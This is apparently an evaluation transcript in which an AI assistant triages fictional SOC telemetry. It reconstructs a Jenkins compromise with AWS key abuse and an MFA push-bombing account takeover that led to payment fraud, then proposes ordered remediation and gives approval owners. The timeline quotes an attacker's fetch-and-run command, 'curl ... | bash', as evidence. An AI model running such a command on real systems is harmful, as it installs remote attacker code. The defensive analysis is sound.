# round2-baseline - round2-hunt
_2026-12-16 14:52_

## Task
It is 2026-12-15 09:00 UTC. Above is the last ~36h of telemetry plus the change calendar.
No analyst has looked at it yet.

1. Triage it. Find every real security incident, and correlate signals across sources.
   For each one, say explicitly whether it matches anything you remember (incident IDs,
   reused infrastructure, recurring technique) and whether a past remediation failed or regressed.
2. Dismiss benign activity explicitly, with the reason/baseline.
3. Propose remediation per incident, ordered. Mark each action
   `CONTAIN-NOW` (safe for the SOC to do immediately) or `NEEDS-APPROVAL` (state the owner).
4. Assign new incident IDs starting at INC-2026-051 and record them in memory; update any
   past records, playbooks and IOCs that this evidence changes.

End your answer with a fenced ```json block, exactly this shape:
{"incidents": [{"id": "", "title": "", "severity": "low|medium|high|critical",
  "related_past_incidents": [], "key_entities": [], "regressed_controls": [],
  "remediation": [{"action": "", "type": "CONTAIN-NOW|NEEDS-APPROVAL", "owner": ""}]}],
 "dismissed": [{"signal": "", "reason": ""}]}


## Answer
**Memory check first:** `/mnt/memory/incident-memory/` was empty. There was no INDEX.md and no earlier incidents, IOCs or playbooks. So **nothing below matches anything I remember, and I can't confirm that any past remediation failed.** I created the store and recorded what I found (file list at the end). The "regressed controls" below come from this telemetry and the change calendar, not from memory.

## Real incidents

### INC-2026-051: build-agent-07 compromise → stolen ci-deploy AWS key → cloud abuse (CRITICAL, still active)
This is one chain across EDR, netflow and CloudTrail:
- **Dec 14 22:47:31**: on build-agent-07 (10.40.1.27), the `jenkins` user's java process ran `curl -s http://203.0.113.66/k.sh | bash` (T1190/T1059.004, T1105). Netflow shows 1.8 MB downloaded from 203.0.113.66:80.
- **22:47:39–40**: a hidden program, `/tmp/.cache/kworker`, was written (T1036.005, T1564.001) and the `jenkins` crontab now runs it every 5 minutes (T1053.003). The host has called out to 203.0.113.66:443 about every 5 minutes since. **The last call was at 04:10Z, so the attacker still has access.**
- **23:05**: it read `credentials.xml` and `secrets/master.key` (T1552.001). That means every secret stored in Jenkins should be treated as stolen. **23:06**: 88 KB was sent out to 203.0.113.66 (T1041).
- **Dec 15 04:02–04:04**: the ci-deploy key **AKIACORVIDCIDEPLOY02** was used from **198.51.100.77 (AS9009 M247)** with Boto3. Calls: GetCallerIdentity, DescribeRegions, then **RunInstances 10× c5.4xlarge in ap-southeast-1 (succeeded)** and CreateKeyPair (T1078.004, T1580, T1496, probably cryptomining). Normally this key is used from build-agent-03 (10.40.1.21) in eu-west-1 at about 03:10Z.
- **Controls that slipped (from the change calendar):**
  - CHG-8801 put build-agent-07 on the **older, non-hardened AMI** `jenkins-agent-2025.09` "until after peak". That is the likely way in.
  - CHG-8790 ("no functional change") moved build-prod into ou-Platform, which has `p-fullaws` attached. The ap-southeast-1 launch was not blocked, so a region guardrail may have been lost in the move. I haven't confirmed this and have logged it as an open question.
  - The high-severity EDR alert went unactioned for about 10 hours.

**Remediation, in order:**
1. `CONTAIN-NOW`: take a memory and disk snapshot of build-agent-07, then isolate it from the network with EDR.
2. `CONTAIN-NOW`: block 203.0.113.66 and 198.51.100.77 at egress and the perimeter.
3. `CONTAIN-NOW`: deactivate (don't delete) AKIACORVIDCIDEPLOY02 and revoke active sessions for roles assumed with it. Nightly deploys will break, so tell Platform.
4. `CONTAIN-NOW`: stop (don't terminate) the 10 ap-southeast-1 instances, tag and snapshot them, and record the attacker's key pair.
5. `CONTAIN-NOW`: search CloudTrail in all regions for activity from this key or IP, especially CreateUser/CreateAccessKey, Lambda and other regions.
6. `NEEDS-APPROVAL` (Platform / Jenkins owner): rotate every credential in Jenkins credentials.xml.
7. `NEEDS-APPROVAL` (Dana Brooks, Platform): terminate the instances, rebuild the agent from the hardened AMI, retire `jenkins-agent-2025.09`, and patch Jenkins.
8. `NEEDS-APPROVAL` (Dana Brooks / cloud governance): compare the SCPs on Workloads and Platform, and restore region and instance-type guardrails on ou-Platform.
9. `NEEDS-APPROVAL` (Platform): replace the long-lived CI key with OIDC or an instance role restricted to Corvid IPs or the VPC.

### INC-2026-052: j.alvarez account takeover by MFA push bombing → payment-fraud emails (CRITICAL)
- **01:31Z**: correct password for j.alvarez (Finance AP contractor, started Nov 18) from **198.51.100.23 (M247)**. Then **19 rejected Okta pushes**, and the 20th was approved at 01:43:12 (T1621). The contractor policy uses plain push with **no number matching**.
- **01:47**: 312 mail items read (T1114.002).
- **01:51**: a hidden inbox rule named `..` was created. Mail containing invoice/payment/remittance/bank/IBAN is forwarded to **ap-remittance@corvidfreight-billing.com** (a lookalike domain), marked read and moved to RSS Feeds (T1114.003, T1564.008).
- **02:06**: the "updated remittance / banking details effective immediately" email went to **14 external recipients** (T1534/T1656).
- **Possible link to 051:** both used the same /24 and ASN (M247 198.51.100.0/24), about 2.5 hours apart. Medium confidence, because M247 is a common VPS/VPN provider. Logged in open-questions.

**Remediation, in order:**
1. `CONTAIN-NOW`: suspend j.alvarez in Okta, clear sessions, and revoke M365 tokens.
2. `CONTAIN-NOW`: export the `..` rule as evidence, then remove it. Check for other forwarding, delegates, OAuth grants and newly added MFA factors.
3. `CONTAIN-NOW`: block corvidfreight-billing.com in mail flow and block 198.51.100.23 in conditional access.
4. `CONTAIN-NOW`: search the tenant for any other mail to or rules pointing at that domain, and any other sign-ins from AS9009.
5. `NEEDS-APPROVAL` (Finance AP lead / CFO): freeze bank-detail changes and payments, and call all 14 recipients through known contacts.
6. `NEEDS-APPROVAL` (IAM / Okta owner): reset j.alvarez's password and MFA, and require number matching or FIDO2 for Contractors-Finance and everyone else.
7. `NEEDS-APPROVAL` (M365 admin): turn off external auto-forwarding for the whole tenant. `NEEDS-APPROVAL` (Legal): take down the lookalike domain.

### INC-2026-053: r.nakamura rejected 3 pushes, then accepted (LOW, needs checking)
On Dec 14 at 13:20, there were 3 rejected pushes, then a plain-push login (no number matching) from Corvid VPN 192.0.2.9. Coming from the VPN and with nothing malicious afterwards, it's probably just the user. But it looks the same as the push-bombing in 052, so I haven't dismissed it.
- `CONTAIN-NOW`: confirm with r.nakamura by another channel.
- `NEEDS-APPROVAL` (IAM owner): require number matching for this account.

## Dismissed as benign
- **scanner-01 (10.20.0.5) SYN sweeps at 02:00Z**: this is the nightly Nessus scan.
- **WAF blocks from 198.18.20.5 and .11**: Bastion pentest, approved range, in-scope hosts only, all blocked. Note that the pentest scope excludes identity, cloud and build, so it does **not** explain 051 or 052.
- **WAF ALLOW from 203.0.113.200**: normal customer tracking traffic. It's in the same /24 as the attacker's 203.0.113.66, but there's nothing linking them.
- **s.okafor**: 5 wrong passwords, then success with number matching from the VPN. Looks like typos.
- **m.chen**: normal VPN login and normal mailbox access.
- **l.moreau reading p.raman's mailbox**: approved under CHG-8812 (Helena Duarte, Dec 12–Jan 6), from the VPN with number matching.
- **ci-deploy on Dec 14 at 03:10 and build-agent-03 netflow to AWS**: the normal nightly deploy.
- **dana.brooks MoveAccount/AttachPolicy on Nov 28**: approved under CHG-8790. Not malicious, but it may have weakened the guardrails (see 051).
- **j.alvarez HR onboarding**: a real hire. The account is genuine; the session on Dec 15 was not.

## Memory written (`/mnt/memory/incident-memory/`)
- INDEX.md and environment.md (baselines, owners, weak spots).
- iocs.md (12 indicators, plus a "not IOCs" note).
- open-questions.md, covering:
  - whether 051 and 052 are the same actor
  - the SCP difference between Workloads and Platform
  - the Jenkins vulnerability used to get in
  - r.nakamura's confirmation
  - what the 14 recipients did
- Incident records INC-2026-051, 052 and 053.
- 4 pattern files, 2 playbooks (results not yet known) and 4 Sigma-style detections.

```json
{"incidents": [
 {"id": "INC-2026-051", "title": "build-agent-07 Jenkins RCE -> credential theft -> ci-deploy AWS key abuse (10x c5.4xlarge in ap-southeast-1)", "severity": "critical",
  "related_past_incidents": [], "key_entities": ["build-agent-07", "10.40.1.27", "jenkins", "203.0.113.66", "/tmp/.cache/kworker", "ci-deploy", "AKIACORVIDCIDEPLOY02", "198.51.100.77", "AS9009 M247", "build-prod", "ap-southeast-1", "jenkins-agent-2025.09", "ou-Platform"],
  "regressed_controls": ["Hardened AMI requirement bypassed by CHG-8801 exception", "build-prod SCP guardrails possibly lost by CHG-8790 OU move with p-fullaws (unverified)", "Long-lived CI key with no source-IP restriction", "High-severity EDR alert unactioned ~10h"],
  "remediation": [
   {"action": "Snapshot memory/disk then EDR network-isolate build-agent-07", "type": "CONTAIN-NOW", "owner": "SOC"},
   {"action": "Block 203.0.113.66 and 198.51.100.77 at egress/perimeter", "type": "CONTAIN-NOW", "owner": "SOC"},
   {"action": "Deactivate access key AKIACORVIDCIDEPLOY02 and revoke active role sessions; notify Platform", "type": "CONTAIN-NOW", "owner": "SOC"},
   {"action": "Stop (not terminate), tag and snapshot the 10 attacker instances in ap-southeast-1; record attacker key pair", "type": "CONTAIN-NOW", "owner": "SOC"},
   {"action": "Search CloudTrail in all regions for activity from the key or 198.51.100.77 (IAM persistence, other regions)", "type": "CONTAIN-NOW", "owner": "SOC"},
   {"action": "Rotate every secret in Jenkins credentials.xml (master.key was read)", "type": "NEEDS-APPROVAL", "owner": "Platform / Jenkins owner"},
   {"action": "Terminate attacker instances, rebuild build-agent-07 from hardened AMI, retire jenkins-agent-2025.09, patch Jenkins", "type": "NEEDS-APPROVAL", "owner": "Dana Brooks (Platform)"},
   {"action": "Compare Workloads and Platform SCPs; restore region/instance-type guardrails on ou-Platform", "type": "NEEDS-APPROVAL", "owner": "Dana Brooks / Cloud governance"},
   {"action": "Replace long-lived CI key with OIDC/instance role restricted to Corvid IPs or the VPC", "type": "NEEDS-APPROVAL", "owner": "Platform"}]},
 {"id": "INC-2026-052", "title": "j.alvarez MFA push-fatigue account takeover -> BEC: lookalike forwarding rule + fraudulent bank-detail email to 14 externals", "severity": "critical",
  "related_past_incidents": [], "key_entities": ["j.alvarez", "Contractors-Finance", "198.51.100.23", "AS9009 M247", "corvidfreight-billing.com", "ap-remittance@corvidfreight-billing.com", "inbox rule '..'"],
  "regressed_controls": ["Okta policy for Contractors-Finance allows plain push without number matching", "External auto-forwarding permitted", "No conditional access block for hosting ASNs"],
  "remediation": [
   {"action": "Suspend j.alvarez in Okta, clear sessions, revoke M365 tokens", "type": "CONTAIN-NOW", "owner": "SOC"},
   {"action": "Export then remove inbox rule '..'; check other forwarding, delegates, OAuth grants, new MFA factors", "type": "CONTAIN-NOW", "owner": "SOC"},
   {"action": "Block corvidfreight-billing.com in mail flow and 198.51.100.23 in conditional access", "type": "CONTAIN-NOW", "owner": "SOC"},
   {"action": "Search tenant for other rules or mail to the lookalike domain and other sign-ins from AS9009", "type": "CONTAIN-NOW", "owner": "SOC"},
   {"action": "Freeze bank-detail changes and payments; call all 14 recipients through known contacts", "type": "NEEDS-APPROVAL", "owner": "Finance AP lead / CFO"},
   {"action": "Reset j.alvarez password and MFA; require number matching or FIDO2 for all groups", "type": "NEEDS-APPROVAL", "owner": "IAM / Okta owner"},
   {"action": "Disable external auto-forwarding tenant-wide", "type": "NEEDS-APPROVAL", "owner": "M365 admin"},
   {"action": "Take down lookalike domain", "type": "NEEDS-APPROVAL", "owner": "Legal"}]},
 {"id": "INC-2026-053", "title": "r.nakamura 3 rejected pushes then plain-push success from VPN - needs checking", "severity": "low",
  "related_past_incidents": [], "key_entities": ["r.nakamura", "192.0.2.9"],
  "regressed_controls": ["Plain push without number matching allowed for r.nakamura"],
  "remediation": [
   {"action": "Confirm with r.nakamura by another channel that the pushes were theirs; escalate if not", "type": "CONTAIN-NOW", "owner": "SOC"},
   {"action": "Require number matching for this account", "type": "NEEDS-APPROVAL", "owner": "IAM / Okta owner"}]}],
 "dismissed": [
  {"signal": "scanner-01 10.20.0.5 TCP SYN sweeps of 10.40.0.0/16 at 02:00Z", "reason": "Nightly Nessus scan per change calendar"},
  {"signal": "WAF blocks (sqli/xss/lfi) from 198.18.20.5 and 198.18.20.11", "reason": "Approved Bastion pentest Dec 14-18, range 198.18.20.0/24, in-scope hosts portal/api, all blocked"},
  {"signal": "WAF ALLOW 203.0.113.200 /track", "reason": "Normal customer traffic; no link to 203.0.113.66"},
  {"signal": "s.okafor 5 failed logins then success", "reason": "Corvid VPN AS64500, number-matching MFA success; looks like password typos"},
  {"signal": "m.chen login and 41 MailItemsAccessed", "reason": "Corvid VPN, number-matching MFA, normal volume"},
  {"signal": "l.moreau FullAccess and access to p.raman mailbox", "reason": "Approved CHG-8812 (Helena Duarte) for Dec 12 - Jan 6; VPN plus number matching"},
  {"signal": "ci-deploy AssumeRole Dec 14 03:10 and build-agent-03 netflow to AWS API", "reason": "Normal nightly deploy from 10.40.1.21 in eu-west-1"},
  {"signal": "dana.brooks MoveAccount/AttachPolicy Nov 28", "reason": "Approved CHG-8790; not malicious, but flagged as possible guardrail regression contributing to INC-2026-051"},
  {"signal": "j.alvarez HR onboarding Nov 18", "reason": "Real contractor hire; the account is legitimate, the Dec 15 session was not"}]}
```
